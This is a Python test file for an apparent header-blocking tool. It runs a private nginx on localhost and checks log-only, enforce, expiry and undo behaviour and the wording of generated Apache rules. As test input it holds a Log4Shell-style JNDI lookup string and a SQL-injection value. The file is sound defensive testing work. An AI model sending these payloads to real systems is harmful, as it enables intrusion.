#!/usr/bin/env python3
"""r37: header rules in a real nginx (private copy, own folder and port, no root): log-only, enforce, end date, undo.
The patterns of the printed Apache rule are read by a PCRE (grep -P), and the text warns about the access log. No network
beyond 127.0.0.1; Apache itself is not run."""
import datetime
import http.client
import importlib.machinery
import importlib.util
import os
import re
import shutil
import socket
import subprocess
import time
import unittest
import sys

sys.dont_write_bytecode = True
HERE = os.path.dirname(os.path.abspath(__file__))


def load(name, path):
    loader = importlib.machinery.SourceFileLoader(name, path)
    module = importlib.util.module_from_spec(importlib.util.spec_from_loader(name, loader))
    loader.exec_module(module)
    return module


tb = load("tb_r37", os.path.join(HERE, "test_block.py"))
zd = load("zd_r37", os.path.join(HERE, "test_r34_zd.py"))
vwb = tb.vwb


@unittest.skipIf(os.name == "nt" or not tb.NGINX, "needs nginx on Linux")
class HeadersInNginx(tb.InPlace):
    def start(self):
        with socket.socket() as s:
            s.bind(("127.0.0.1", 0))
            self.port = s.getsockname()[1]
        temp = "".join("  %s_temp_path %s/t;\n" % (x, self.d) for x in ("client_body", "proxy", "fastcgi", "uwsgi", "scgi"))
        with open(self.d + "/nginx.conf", "w") as f:
            f.write("worker_processes 1;\nerror_log %(d)s/error.log;\npid %(d)s/pid;\nevents { worker_connections 64; }\nhttp {\n  access_log %(d)s/access.log;\n%(t)s"
                    "  include %(d)s/rules/http-*.conf;\n  set_real_ip_from 127.0.0.1;\n  real_ip_header X-Test;\n  server {\n    listen 127.0.0.1:%(p)d;\n"
                    "    include %(d)s/rules/server-*.conf;\n    location / { return 200 ok; }\n  }\n}\n" % {"d": self.d, "p": self.port, "t": temp})
        with open(self.program, "w") as f:
            f.write("#!/bin/sh\nexec %s -p %s/ -e %s/error.log -c %s/nginx.conf \"$@\"\n" % (tb.NGINX, self.d, self.d, self.d))
        r = subprocess.run([self.program], capture_output=True, text=True, timeout=30)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.addCleanup(subprocess.run, [self.program, "-s", "stop"], capture_output=True, timeout=30)

    def ask(self, name, value, client=tb.OUTSIDE):
        c = http.client.HTTPConnection("127.0.0.1", self.port, timeout=10)
        c.request("GET", "/shop/item/1", headers={"X-Test": client, name: value})
        code = c.getresponse().status
        c.close()
        return code

    def settle(self, want, name, value):
        good = 0
        for _ in range(200):
            good = good + 1 if self.ask(name, value) == want else 0
            if good == 10:
                return
            time.sleep(0.05)
        self.fail("%s: %s did not become %d" % (name, value, want))

    def test_log_only_enforce_undo(self):
        self.start()
        bad = "${jndi:ldap://a.example/x}"
        self.vw("apply", "--route", tb.ROUTE, "--shape", ",".join(vwb.SHAPES), "--in", "user-agent", "--yes")
        i = re.search(r"^(b[0-9a-f]{8}):", self.out).group(1)
        self.assertEqual(self.ask("User-Agent", bad), 200)
        self.assertIn("1 would be blocked", self.vw("list"))
        self.vw("enforce", i, "--allow", tb.ADMIN, "--yes")
        self.settle(403, "User-Agent", bad)
        for shape, value in zd.HEADER_ATTACKS:
            self.assertEqual(self.ask("User-Agent", value), 403, (shape, value))
        for value in zd.HEADER_ORDINARY:
            self.assertEqual(self.ask("User-Agent", value), 200, value)
        self.assertEqual(self.ask("User-Agent", bad, client=tb.ADMIN), 200)
        self.assertEqual(self.ask("Cookie", bad), 200)                  # only the header named
        self.vw("undo", i)
        self.settle(200, "User-Agent", bad)

    def test_cookie_and_own_header_and_end_date(self):
        self.start()
        for place, name in (("cookie", "Cookie"), ("header:X-Api-Thing", "X-Api-Thing")):
            for last, want in ((datetime.date.today() + datetime.timedelta(1), 403), (datetime.date.today() - datetime.timedelta(3), 200)):
                os.makedirs(self.rules, exist_ok=True)
                http_text, server = vwb.Rule(tb.ROUTE, ["sql"], expires=last.isoformat(), place=place).nginx()
                for kind, text in (("http", http_text), ("server", server)):
                    with open("%s/%s-t.conf" % (self.rules, kind), "w") as f:
                        f.write(text)
                subprocess.run([self.program, "-s", "reload"], check=True, capture_output=True, timeout=30)
                time.sleep(0.5)
                self.settle(want, name, "a=x' or 1=1--")
                self.assertEqual(self.ask(name, "session=abc123; theme=dark"), 200)


for _name in dir(tb.InPlace):
    if _name.startswith("test") and _name not in HeadersInNginx.__dict__:
        setattr(HeadersInNginx, _name, None)
del _name


class Apache(unittest.TestCase):
    def test_text_warns_about_the_access_log(self):
        text = vwb.Rule(tb.ROUTE, ["sql"], allow=["203.0.113.9"], place="user-agent").apache()
        for words in ("server-wide access log", "${APACHE_LOG_DIR}", "To undo"):
            self.assertIn(words, text)

    @unittest.skipUnless(os.name != "nt" and shutil.which("grep"), "needs grep -P")
    def test_header_patterns_read_by_pcre(self):
        def fits(patterns, value):
            return any(subprocess.run(["grep", "-Piq", "-e", p], input=value + "\n", text=True).returncode == 0 for p in patterns)
        for shape, value in zd.HEADER_ATTACKS:
            text = vwb.Rule(tb.ROUTE, [shape], allow=["203.0.113.9"], place="user-agent").apache()
            patterns = [x.split(" ")[2] for x in text.splitlines() if x.startswith("RewriteCond %{HTTP:User-Agent} ")]
            self.assertTrue(patterns)
            self.assertTrue(fits(patterns, value), (shape, value))
            for ordinary in zd.HEADER_ORDINARY[:3]:
                self.assertFalse(fits(patterns, ordinary), (shape, ordinary))


class PrintedWording(unittest.TestCase):
    def test_apache_block_line_still_marks_for_the_log(self):
        rule = tb.vwb.Rule(tb.ROUTE, ["sql"], allow=["203.0.113.9"])
        text = rule.apache()
        self.assertIn("#   RewriteRule ^ - [F,E=VORWATCH_%s:1]" % rule.id, text)
        self.assertIn("env=VORWATCH_%s" % rule.id, text)

    def test_only_the_nginx_print_says_it_blocks_at_once(self):
        def printed(kind):
            r = subprocess.run([sys.executable, "-I", os.path.join(tb.ROOT, "bin", "vorwatch-block"), "--route", tb.ROUTE, "--shape", "sql",
                                "--allow", "203.0.113.9", "--for", kind], capture_output=True, text=True, timeout=60)
            self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
            return r.stdout
        self.assertIn("THIS BLOCKS AT ONCE", printed("nginx"))
        self.assertIn("return 403", printed("nginx"))
        for kind in ("fail2ban", "modsecurity", "apache", "caddy"):
            self.assertNotIn("BLOCKS AT ONCE", printed(kind))
            self.assertIn("log-only", printed(kind).lower())


if __name__ == "__main__":
    unittest.main()
